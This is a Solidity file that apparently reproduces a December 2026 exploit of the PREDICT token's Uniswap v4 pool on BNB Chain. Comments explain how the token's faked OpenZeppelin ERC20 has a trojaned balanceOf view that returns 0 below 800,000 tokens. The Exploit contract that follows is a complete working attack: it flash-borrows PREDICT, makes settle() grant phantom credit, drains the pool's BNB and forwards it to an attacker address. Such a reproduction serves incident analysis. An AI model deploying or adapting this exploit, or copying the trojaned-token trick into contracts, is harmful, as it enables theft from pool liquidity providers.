// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.27;

// Playground reproduction of the 2026-12-10 PREDICT incident (BNB Chain).
// Same calls as the Foundry suite, with no cheats: the attack needs no seed at
// all. Every token of PREDICT it uses is flash-borrowed from the Uniswap v4
// PoolManager with take() and returned with transfer() inside the same unlock,
// and the 14.599298967413452269 BNB it keeps is taken straight out of the pool.
//
// PREDICT's verified source imports a file named
// "@openzeppelin/contracts@5.7.0/token/ERC20/ERC20.sol" that is NOT the real
// OpenZeppelin ERC20. Its only change is the balanceOf *view*, which returns the
// real balance only when it is >= 800,000 PREDICT and returns 0 otherwise, while
// transfer/_update keep real balances intact. Uniswap v4 settles ERC20 payments
// by DIFFERENCE: sync() snapshots balanceOf(PoolManager), tokens are transferred
// in, settle() credits balanceOf(now) - snapshot, and both reads go through the
// trojaned view. Borrowing PREDICT below the 800,000 cliff makes the snapshot
// read 0; returning it makes settle credit the manager's whole real balance for a
// near-zero net deposit, so the swap debt is paid with phantom credit.

address constant ATTACKER = 0x1111111111111111111111111111111111111111;
address constant PREDICT = 0xfAb8d3b7830ACEEC3475cdaB5d5Fd7A482d52C57;
address constant POOL_MANAGER = 0x28e2Ea090877bF75740558f6BFB36A5ffeE9e9dF;
address constant NATIVE_BNB = address(0); // currency0 of the pool

uint24 constant POOL_FEE = 75;
int24 constant POOL_TICK_SPACING = 1;
uint256 constant THRESHOLD = 800_000 ether; // PREDICT balanceOf cliff

// Uniswap v4 rejects price limits equal to TickMath's bounds, so use bound - 1.
uint160 constant V4_MAX_USABLE_SQRT_PRICE = 1_461_446_703_485_210_103_287_273_052_203_988_822_378_723_970_341;

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

struct PoolKey {
    address currency0;
    address currency1;
    uint24 fee;
    int24 tickSpacing;
    address hooks;
}

struct SwapParams {
    bool zeroForOne;
    int256 amountSpecified;
    uint160 sqrtPriceLimitX96;
}

interface IUniswapV4PoolManager {
    function unlock(bytes calldata data) external returns (bytes memory);
    function swap(PoolKey memory key, SwapParams memory params, bytes calldata hookData) external returns (int256);
    function settle() external payable returns (uint256);
    function sync(address currency) external;
    function take(address currency, address to, uint256 amount) external;
}

contract Exploit {
    IUniswapV4PoolManager private constant MANAGER = IUniswapV4PoolManager(POOL_MANAGER);

    PoolKey private poolKey =
        PoolKey({currency0: NATIVE_BNB, currency1: PREDICT, fee: POOL_FEE, tickSpacing: POOL_TICK_SPACING, hooks: address(0)});

    function run() external payable {
        // Open a v4 lock; all of the attack runs inside unlockCallback below.
        MANAGER.unlock("");
        // The BNB taken out of the pool was forwarded to the attacker inside the callback.
    }

    function unlockCallback(bytes calldata) external returns (bytes memory) {
        require(msg.sender == POOL_MANAGER, "only PoolManager");

        // The pool's whole PREDICT reserve, read truthfully because it is above the cliff.
        uint256 reserve = IERC20(PREDICT).balanceOf(POOL_MANAGER);

        // 1. Sell the entire PREDICT reserve for native BNB (exact input, currency1 -> currency0).
        int256 packed = MANAGER.swap(
            poolKey,
            SwapParams({zeroForOne: false, amountSpecified: -int256(reserve), sqrtPriceLimitX96: V4_MAX_USABLE_SQRT_PRICE}),
            ""
        );
        int128 deltaBnb = int128(packed >> 128); // currency0 (native BNB) delta, positive = owed to us
        int128 deltaPredict = int128(packed); // currency1 (PREDICT) delta, negative = we owe
        uint256 bnbOut = uint256(uint128(deltaBnb));
        uint256 debt = uint256(uint128(-deltaPredict)); // PREDICT we owe == reserve

        // 2. Cover the PREDICT debt with two phantom-credit cycles, borrowing from the manager itself.
        //    Each settle credits the manager's full real balance (snapshot was 0 below the cliff).
        //    Pick borrow sizes so the two credits sum to exactly `debt`.
        uint256 q1 = reserve - (THRESHOLD - 1); // drop manager to threshold-1 (balanceOf -> 0)
        uint256 net1 = reserve - q1;
        uint256 net2 = debt - net1;
        uint256 q2 = reserve - net2;

        // VULN: the trojaned balanceOf cliff turns each borrow-and-return cycle into free credit.
        _phantomCredit(q1);
        _phantomCredit(q2);
        // deltaPredict now nets to zero: -debt + net1 + net2 == 0.

        // 3. Take the native BNB out, zeroing the BNB credit.
        MANAGER.take(NATIVE_BNB, address(this), bnbOut);

        // 4. Forward the proceeds to the attacker EOA.
        (bool ok,) = ATTACKER.call{value: address(this).balance}("");
        require(ok, "forward failed");
        return "";
    }

    // Borrow `amount` PREDICT from the manager (dropping its real balance below the cliff so balanceOf reads
    // 0), snapshot, return the full `amount`, then settle. The manager credits balanceOf(now) - 0, i.e. its
    // entire real balance, while our net PREDICT outflow for the cycle is zero.
    function _phantomCredit(uint256 amount) internal {
        MANAGER.take(PREDICT, address(this), amount); // real balance moves; balanceOf(manager) -> 0
        MANAGER.sync(PREDICT); // snapshot 0
        IERC20(PREDICT).transfer(POOL_MANAGER, amount); // return it; manager back above the cliff
        MANAGER.settle(); // credit = full balanceOf - 0
    }

    receive() external payable {}
}
